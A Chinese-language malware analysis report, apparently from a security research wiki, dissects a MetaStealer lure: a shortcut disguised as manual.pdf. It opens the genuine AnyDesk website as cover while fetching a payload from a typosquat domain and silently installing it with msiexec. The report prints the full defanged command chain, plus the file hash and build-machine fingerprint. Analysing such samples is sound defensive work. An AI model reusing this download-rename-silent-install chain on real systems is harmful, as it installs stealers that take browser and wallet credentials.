# [sample] MetaStealer 说明文档诱饵与伪 PDF 改名 MSI 静默安装样本（manual.pdf.lnk · 真官网掩护与 anydesck[.]net 下载 fhst.pdf 改名 su35sp.ms · bf90501b）

* **攻击类型**：其他用户行为诱骗（Windows LNK 快捷方式双扩展名与 Edge 图标伪装 + 真实官网掩护与伪 PDF 本地重命名静默安装 MSI / Masqueraded LNK + Extension-Swap MSI Dropper） · 以 `manual.pdf.lnk` 诱导双击后借正版 `anydesk[.]com` 网站作为前台视觉掩护，后台从拼写劫持域 `anydesck[.]net` 下载伪装为 `fhst.pdf` 的文件存为 `%TEMP%\manual.pdf`，随即本地重命名为 `%TEMP%\su35sp.ms` 并以 `msiexec /qn` 无提示安装
* **活跃时间与地区**：2025-10-28 首次捕获（MalwareBazaar 归档；LNK 访问时间戳 `2025-10-27T14:20:07Z`，比同源样本 `7e842508` 早一天） · 面向 Windows 桌面端用户（构建机标识同为 `desktop-gm3ka0f`，与 `7e842508` 共享完全相同的 LNK 模板时间戳 `2024-05-23T19:29:00Z`）；具体受害地区、感染数量与涉案金额未在公开样本档案中披露
* **涉事软件与样本**：
  * **诱饵载体文件名**：`manual.pdf.lnk`（原档案记录原始文件名；`3,015` 字节 Windows Shell Link `.lnk`，魔数 `0x4C000000`，图标指向 `msedge.exe` 索引 `11`，窗口模式 `SW_SHOWMINNOACTIVE = 7`）
  * **构建主机追踪指纹（静态提取自 TrackerDataBlock）**：`desktop-gm3ka0f`
  * **合法掩护域名**：`hxxps://anydesk[.]com`
  * **恶意下载端点与本地改名链（已去活）**：`hxxps://anydesck[.]net/download/fhst[.]pdf` -> 暂存为 `%TEMP%\manual.pdf` -> 重命名为 `%TEMP%\su35sp.ms`（远端 MSI 载荷未包含于本地 `.lnk` 归档内）
  * **恶意家族与归属标签**：`MetaStealer-AnyDesck-LNK`（原档案与 MalwareBazaar 标签为 `MetaStealer`；注：`.lnk` 本身不含二阶段 PE 字节，家族归属源自归档情报标签）
  * **SHA-256**：`bf90501b49ed366ef57d92c6e49cb36b35772043525ab9351fe5b72fa51d68b6`
  * **本地样本总库**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/MetaStealer-AnyDesck-LNK_bf90501b49ed_bf90501b49ed366ef57d92c6e49cb36b35772043525ab9351fe5b72fa51d68b6.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/MetaStealer-AnyDesck-LNK_bf90501b49ed366e.lnk`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：以“说明文档 `manual.pdf`”结合 Edge 图标诱导点击快捷方式

* **行为序列与强迫交互**：
  1. 依据原档案记录，攻击者将 `3,015` 字节快捷方式命名为 `manual.pdf.lnk`，并在快捷方式内部设置 `IconLocation` 为 `msedge.exe`（索引 `11`），借助系统隐藏 `.lnk` 扩展名的默认行为伪装成 PDF 文档图标。
  2. 对比隔日样本 `7e842508`，两者拥有完全一致的目标创建/写入时间（`2024-05-23T19:29:00Z`）与构建机 `desktop-gm3ka0f`，表明出自同一自动化 LNK 生成器。
* **真实诱骗原话 / 界面文案**：

> **【诱饵文件名与伪装路径（源自原档案与 LNK 命令行文本）】**
> * `"manual.pdf"`（英语：“操作手册.pdf”；作为 LNK 显示名及 `%TEMP%` 暂存文件名使用）

#### 阶段 2：最小化执行并借正版 `anydesk.com` 官网页面转移受害者注意力

* **行为序列与强迫交互**：
  1. 双击快捷方式后，`ShowCommand = 7` 使 `cmd.exe` 在后台最小化启动，避免终端黑框打断视觉体验。
  2. 命令行优先通过 `start msedge "hxxps://anydesk[.]com"` 打开真实的 AnyDesk 官网页面，作为前景“明线”掩护。
* **真实诱骗原话 / 界面文案**：原文未披露浏览器页面额外弹窗文案（直接呈现官方 `anydesk.com` 网页）。

#### 阶段 3：后台下载 `fhst.pdf` 并本地改名为 `.ms` 触发静默 MSI 安装

* **行为序列与强迫交互**：
  1. 当 `start msedge` 成功返回后，逻辑与符号 `&&` 触发后台 `curl -sLo "%TEMP%\manual.pdf" "hxxps://anydesck[.]net/download/fhst[.]pdf"`，从拼写劫持域 `anydesck[.]net` 下载后缀伪装为 `.pdf` 的 MSI 载荷并暂存为 `%TEMP%\manual.pdf`。
  2. 为规避部分终端规则对下载即执行或直接由 `curl` 落盘 `.msi` 后缀的审计，脚本紧接着执行 `ren "%TEMP%\manual.pdf" "su35sp.ms"` 将本地文件改为非标准后缀 `su35sp.ms`，再调用 `msiexec /i "%TEMP%\su35sp.ms" /qn` 静默安装；依据原档案记录，该阶段用于植入 `MetaStealer` 窃取浏览器与加密钱包凭据。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **Windows Shell Link（`.lnk`）结构与同源指纹（实样 `bf90501b...lnk`，3,015 字节）**：
  * **基础属性**：`LinkFlags = 0x000042FB`，`TargetSize = 236,544` 字节（`cmd.exe`），`ShowCommand = 7`（`SW_SHOWMINNOACTIVE`），`IconIndex = 11`。
  * **追踪与环境块**：`TrackerDataBlock` 暴露构建机 `MachineID = desktop-gm3ka0f`；`EnvironmentVariableDataBlock` 包含 `%comspec%` 与 `%ProgramFiles%\Microsoft\Edge\Application\msedge.exe`。
* **明文命令链与 `7e842508` 变体差异对照（URL 已去活）**：

```text
Target      : C:\Windows\System32\cmd.exe (RelativePath: ..\..\..\Windows\System32\cmd.exe)
MachineID   : desktop-gm3ka0f
Arguments   : cmd.exe /c start msedge "hxxps://anydesk[.]com" && curl -sLo "%TEMP%\manual.pdf" "hxxps://anydesck[.]net/download/fhst[.]pdf" && ren "%TEMP%\manual.pdf" "su35sp.ms" && msiexec /i "%TEMP%\su35sp.ms" /qn"
```

* **静态对抗差异**：相较于直接落地 `.ms` 的变体 `7e842508`，本样本在落地环节增加 `manual.pdf -> su35sp.ms` 二次重命名步骤，并将 `/k ... | Taskkill` 调整为 `cmd.exe /c ... && ...` 串联执行。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立外部网页报告（本篇依据原有样本档案及本地实样 `MetaStealer-AnyDesck-LNK_bf90501b49ed366e.lnk` 静态解析整理）
* **真实下载样本**：
  * **MalwareBazaar 样本归档**：[https://bazaar.abuse.ch/sample/bf90501b49ed366ef57d92c6e49cb36b35772043525ab9351fe5b72fa51d68b6/](https://bazaar.abuse.ch/sample/bf90501b49ed366ef57d92c6e49cb36b35772043525ab9351fe5b72fa51d68b6/)（来源池：`live_malwarebazaar`；原档案记录原始文件名 `manual.pdf.lnk`）
  * **SHA-256**：`bf90501b49ed366ef57d92c6e49cb36b35772043525ab9351fe5b72fa51d68b6`
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/MetaStealer-AnyDesck-LNK_bf90501b49ed_bf90501b49ed366ef57d92c6e49cb36b35772043525ab9351fe5b72fa51d68b6.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/MetaStealer-AnyDesck-LNK_bf90501b49ed366e.lnk`
  * **关联本地历史归档路径**：[bf90501b49ed366ef57d92c6e49cb36b35772043525ab9351fe5b72fa51d68b6.lnk](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/bf90501b49ed366e/bf90501b49ed366ef57d92c6e49cb36b35772043525ab9351fe5b72fa51d68b6.lnk)；[bf90501b49ed366ef57d92c6e49cb36b35772043525ab9351fe5b72fa51d68b6.zip](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/raw/bf90501b49ed366ef57d92c6e49cb36b35772043525ab9351fe5b72fa51d68b6.zip)
